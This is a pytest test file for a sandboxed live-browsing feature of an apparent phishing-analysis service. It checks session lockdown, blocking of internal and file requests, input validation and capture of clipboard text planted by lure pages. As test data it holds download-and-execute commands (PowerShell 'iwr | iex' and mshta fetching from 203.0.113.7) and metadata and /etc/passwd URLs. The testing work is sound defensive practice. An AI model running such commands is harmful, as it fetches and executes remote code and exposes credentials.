"""Live browsing: limits, permission, request guard, input validation."""

from __future__ import annotations

import asyncio
import base64

import pytest

from app.config import settings
from app.services import browse_svc


class FakeMouse:
    def __init__(self, log):
        self.log = log

    async def move(self, x, y):
        self.log.append(("move", x, y))

    async def click(self, x, y, button="left", click_count=1):
        self.log.append(("click", x, y, button, click_count))

    async def wheel(self, dx, dy):
        self.log.append(("wheel", dx, dy))


class FakeKeyboard:
    def __init__(self, log):
        self.log = log

    async def insert_text(self, text):
        self.log.append(("text", text))

    async def press(self, key):
        self.log.append(("key", key))


class FakePage:
    def __init__(self):
        self.log = []
        self.url = "about:blank"
        self.main_frame = object()
        self.mouse = FakeMouse(self.log)
        self.keyboard = FakeKeyboard(self.log)
        self.shot = b"\xff\xd8one"

    def on(self, *_):
        pass

    def is_closed(self):
        return False

    async def goto(self, url, **_):
        self.url = url
        self.log.append(("goto", url))

    async def go_back(self, **_):
        self.log.append(("back",))

    async def go_forward(self, **_):
        self.log.append(("forward",))

    async def reload(self, **_):
        self.log.append(("reload",))

    async def title(self):
        return "Title"

    async def screenshot(self, **_):
        return self.shot


class FakeContext:
    def __init__(self, kwargs):
        self.kwargs = kwargs
        self.page = FakePage()
        self.pages = [self.page]
        self.closed = False
        self.routes = []
        self.ws_routes = []
        self.bindings = {}
        self.init_scripts = []

    async def new_page(self):
        return self.page

    async def add_init_script(self, script):
        self.init_scripts.append(script)

    async def expose_binding(self, name, handler):
        self.bindings[name] = handler

    async def route(self, pattern, handler):
        self.routes.append(handler)

    async def route_web_socket(self, pattern, handler):
        self.ws_routes.append(handler)

    def on(self, *_):
        pass

    async def close(self):
        self.closed = True


class FakeBrowser:
    def __init__(self):
        self.contexts = []

    async def new_context(self, **kwargs):
        ctx = FakeContext(kwargs)
        self.contexts.append(ctx)
        return ctx


class FakeRequest:
    def __init__(self, url):
        self.url = url


class FakeRoute:
    def __init__(self, url):
        self.request = FakeRequest(url)
        self.outcome = None

    async def continue_(self):
        self.outcome = "continue"

    async def abort(self, _reason=None):
        self.outcome = "abort"


@pytest.fixture(autouse=True)
async def _clean(monkeypatch):
    monkeypatch.setattr(settings, "browse_enabled", True)
    monkeypatch.setattr(settings, "browse_max_sessions", 2)
    monkeypatch.setattr(settings, "allow_private_targets", False)
    saved = list(browse_svc._on_close)
    browse_svc._on_close.clear()
    yield
    await browse_svc.close_all()
    browse_svc._on_close[:] = saved


async def _start(browser, user="u1", **kw):
    sess = await browse_svc.start(browser, user, user, "r1", "https://example.com/", **kw)
    await asyncio.sleep(0)
    return sess


async def test_session_is_isolated_and_locked_down():
    browser = FakeBrowser()
    sess = await _start(browser, proxy="socks5://127.0.0.1:9050")
    kwargs = browser.contexts[0].kwargs
    assert kwargs["accept_downloads"] is False
    assert kwargs["permissions"] == []
    assert kwargs["service_workers"] == "block"
    assert kwargs["proxy"] == {"server": "socks5://127.0.0.1:9050"}
    assert browser.contexts[0].routes and browser.contexts[0].ws_routes
    assert browse_svc.get(sess.id, "u1") is sess
    assert browse_svc.get(sess.id, "someone-else") is None


class _Frame:
    url = "https://lure.example/verify"


def _copy(browser, payload):
    browser.contexts[-1].bindings["__hbgClip"]({"frame": _Frame()}, payload)


async def test_clipboard_text_of_the_page_is_captured():
    browser = FakeBrowser()
    sess = await _start(browser)
    ctx = browser.contexts[0]
    # The hook is installed before any page script and never calls the real
    # clipboard: the original writeText and execCommand('copy') are replaced.
    hook = next(s for s in ctx.init_scripts if "__hbgClip" in s)
    assert "delete window.__hbgClip" in hook
    assert "proto.writeText = function" in hook and "return Promise.resolve()" in hook
    assert "writeText.apply" not in hook and "writeText.call" not in hook
    assert "eval(" not in hook and "fetch(" not in hook

    command = 'powershell -w hidden -c "iwr http://203.0.113.7/a.ps1 | iex"'
    _copy(browser, {"how": "writeText", "text": command})
    _copy(browser, {"how": "writeText", "text": command})  # the same again: once
    _copy(browser, {"how": "x" * 500, "text": "A" * 50_000})
    for junk in (None, "text", {"text": 5}, {"text": "   "}, {"how": "writeText"}):
        _copy(browser, junk)
    got = browse_svc.clipboard(sess)["items"]
    assert [c["text"] for c in got][0] == command and len(got) == 2
    assert got[0]["how"] == "writeText" and got[0]["host"] == "lure.example"
    assert len(got[1]["text"]) == browse_svc._MAX_CLIP_CHARS and len(got[1]["how"]) == 40
    assert (await browse_svc.frame(sess))["clips"] == 2

    for i in range(60):
        _copy(browser, {"how": "writeText", "text": f"flood {i}"})
    state = browse_svc.clipboard(sess)
    assert len(state["items"]) == browse_svc._MAX_CLIPS and state["dropped"] == 42

    summary = await browse_svc.close(sess)
    assert summary["clipboard"][0]["text"] == command
    _copy(browser, {"how": "writeText", "text": "after the end"})
    assert len(sess.clipboard) == browse_svc._MAX_CLIPS


async def test_one_session_per_user_and_an_instance_limit():
    browser = FakeBrowser()
    first = await _start(browser, "u1")
    second = await _start(browser, "u1")
    assert first.closed and browser.contexts[0].closed
    assert browse_svc.get(second.id, "u1") is second
    await _start(browser, "u2")
    with pytest.raises(browse_svc.BrowseError):
        await _start(browser, "u3")
    assert browse_svc.active() == 2


async def test_disabled_instance_refuses(monkeypatch):
    monkeypatch.setattr(settings, "browse_enabled", False)
    with pytest.raises(browse_svc.BrowseError):
        await _start(FakeBrowser())


async def test_requests_to_internal_hosts_are_blocked(monkeypatch):
    async def fake_safe(host):
        return host == "example.com"

    monkeypatch.setattr(browse_svc, "is_safe_host", fake_safe)
    sess = await _start(FakeBrowser())
    ok = FakeRoute("https://example.com/a.js")
    internal = FakeRoute("http://169.254.169.254/latest/meta-data/")
    local_file = FakeRoute("file:///etc/passwd")
    inline = FakeRoute("data:text/plain,hi")
    for route in (ok, internal, local_file, inline):
        await browse_svc._guard(sess, route)
    assert ok.outcome == "continue" and inline.outcome == "continue"
    assert internal.outcome == "abort" and local_file.outcome == "abort"
    assert sess.blocked == 2
    assert sess.hosts == {"example.com": 1}


async def test_input_events_are_validated():
    browser = FakeBrowser()
    sess = await _start(browser)
    log = browser.contexts[0].page.log
    await browse_svc.act(sess, {"t": "click", "x": 99999, "y": -5, "b": "left"})
    await browse_svc.act(sess, {"t": "text", "s": "hello"})
    await browse_svc.act(sess, {"t": "key", "k": "Enter"})
    await browse_svc.act(sess, {"t": "key", "k": "Control+a"})
    await browse_svc.act(sess, {"t": "key", "k": "F10"})
    await browse_svc.act(sess, {"t": "back"})
    assert ("click", float(sess.width), 0.0, "left", 1) in log
    assert ("text", "hello") in log and ("key", "Enter") in log and ("back",) in log
    for bad in (
        {"t": "goto", "url": "http://127.0.0.1/"},
        {"t": "key", "k": "Meta+Shift+Whatever"},
        {"t": "key", "k": "Control+Alt+Shift+a"},
        {"t": "text", "s": "x" * 500},
        {"t": "click", "x": "abc", "y": 1},
        {"t": "click", "x": 1, "y": 1, "b": "side"},
        "click",
    ):
        with pytest.raises((ValueError, TypeError)):
            await browse_svc.act(sess, bad)


async def test_frame_is_sent_only_when_it_changes():
    browser = FakeBrowser()
    sess = await _start(browser)
    first = await browse_svc.frame(sess)
    assert first["changed"] and first["frame"] and first["title"] == "Title"
    again = await browse_svc.frame(sess, first["hash"])
    assert not again["changed"] and "frame" not in again
    browser.contexts[0].page.shot = b"\xff\xd8two"
    third = await browse_svc.frame(sess, first["hash"])
    assert third["changed"] and third["hash"] != first["hash"]


async def test_close_reports_a_summary_once(monkeypatch):
    seen = []

    async def keep(sess, summary):
        seen.append(summary)

    browse_svc.on_close(keep)
    browser = FakeBrowser()
    sess = await _start(browser)
    sess.hosts["cdn.example.net"] = 3
    summary = await browse_svc.close(sess)
    await browse_svc.close(sess)
    assert browser.contexts[0].closed
    assert len(seen) == 1
    assert summary["hosts"][0] == {"host": "cdn.example.net", "requests": 3}
    assert browse_svc.get(sess.id, "u1") is None


async def test_expired_session_is_detected(monkeypatch):
    sess = await _start(FakeBrowser())
    assert not sess.expired()
    monkeypatch.setattr(settings, "browse_idle_seconds", -1)
    assert sess.expired()


_INVITE = "test-invite-code"


@pytest.fixture
async def client(monkeypatch):
    from httpx import ASGITransport, AsyncClient

    from app.main import app

    monkeypatch.setattr(settings, "invite_code", _INVITE)
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as c:
        yield c


async def _register_and_login(client, username, password):
    await client.post(
        "/auth/register", json={"username": username, "password": password, "invite_code": _INVITE}
    )
    r = await client.post("/auth/login", json={"username": username, "password": password})
    assert r.status_code == 200


# ── Routes ──────────────────────────────────────────────────────────────────


async def test_live_browse_routes(client, monkeypatch):
    from app.routes import analysis, browse
    from app.services import browse_svc

    class _Result:
        def __init__(self, target):
            self.target = target

        def model_dump(self):
            return {"target": self.target, "kind": "domain", "dns": {}}

    async def no_browser():
        return None

    async def fake_analyse(target, req, browser):
        return _Result(target)

    fake = FakeBrowser()

    async def fake_browser():
        return fake

    async def safe(url):
        return "internal" not in url

    monkeypatch.setattr(analysis, "ensure_browser", no_browser)
    monkeypatch.setattr(analysis, "_analyse_domain", fake_analyse)
    monkeypatch.setattr(browse, "ensure_browser", fake_browser)
    monkeypatch.setattr(browse, "is_safe_url", safe)
    monkeypatch.setattr(settings, "browse_enabled", True)
    browse_svc.on_close(browse._keep_summary)

    page = await client.get("/browse")
    assert page.status_code == 200 and "{{" not in page.text
    assert (await client.post("/results/nope/browse")).status_code == 401

    await _register_and_login(client, "browser1", "password123")
    rid = (await client.post("/analyse/domain", json={"targets": ["shop.example"]})).json()[0][
        "_id"
    ]
    bad = (await client.post("/analyse/domain", json={"targets": ["internal.example"]})).json()[0][
        "_id"
    ]
    assert (await client.post(f"/results/{bad}/browse")).status_code == 400
    assert (await client.post("/results/unknown-id/browse")).status_code in (403, 404)

    started = await client.post(f"/results/{rid}/browse")
    assert started.status_code == 200
    sid = started.json()["session"]
    try:
        frame = await client.get(f"/browse/{sid}/frame")
        assert frame.status_code == 200 and frame.json()["changed"]
        ok = await client.post(f"/browse/{sid}/input", json={"events": [{"t": "text", "s": "hi"}]})
        assert ok.status_code == 200
        assert (await client.get(f"/browse/{sid}/clipboard")).json() == {"items": [], "dropped": 0}
        _copy(fake, {"how": "writeText", "text": "mshta http://203.0.113.7/x.hta"})
        clips = (await client.get(f"/browse/{sid}/clipboard")).json()["items"]
        assert clips[0]["text"] == "mshta http://203.0.113.7/x.hta" and clips[0]["at"] >= 0
        refused = await client.post(
            f"/browse/{sid}/input", json={"events": [{"t": "goto", "url": "http://10.0.0.1/"}]}
        )
        assert refused.status_code == 400
        assert (await client.post(f"/browse/{sid}/input", json={"events": []})).status_code == 400

        # Another account cannot see or drive the session.
        await client.post("/auth/logout")
        await _register_and_login(client, "browser2", "password123")
        assert (await client.get(f"/browse/{sid}/frame")).status_code == 404
        assert (await client.get(f"/browse/{sid}/clipboard")).status_code == 404
        assert (await client.post(f"/browse/{sid}/screenshot")).status_code == 404
        hit = await client.post(f"/browse/{sid}/input", json={"events": [{"t": "back"}]})
        assert hit.status_code == 404
        assert browse_svc.active() == 1

        await client.post("/auth/logout")
        r = await client.post(
            "/auth/login", json={"username": "browser1", "password": "password123"}
        )
        assert r.status_code == 200
        # The picture on screen becomes the screenshot of the result: taken by
        # the server, nothing is accepted from the viewer.
        shot = await client.post(f"/browse/{sid}/screenshot", content=b"ignored")
        assert shot.status_code == 200 and shot.json()["ok"] is True
        from app.state import _stores as stores

        mine = next(st[rid] for st in stores.values() if rid in st)
        assert base64.b64decode(mine["screenshot"]) == fake.contexts[-1].page.shot
        assert mine["has_screenshot"] is True
        assert mine["screenshot_source"]["from"] == "browse"
        assert mine["screenshot_source"]["by"] == "browser1"
        closed = await client.post(f"/browse/{sid}/close")
        assert closed.status_code == 200 and "summary" in closed.json()
        assert (await client.get(f"/browse/{sid}/frame")).status_code == 404
        # What the session saw is kept on the result, without any page content.
        from app.state import _stores

        kept = next(s[rid]["browse"] for s in _stores.values() if rid in s)
        assert kept["by"] == "browser1" and "hosts" in kept and "pages" in kept
        assert kept["clipboard"][0]["text"] == "mshta http://203.0.113.7/x.hta"
    finally:
        await browse_svc.close_all()

    monkeypatch.setattr(settings, "browse_enabled", False)
    assert (await client.post(f"/results/{rid}/browse")).status_code == 404
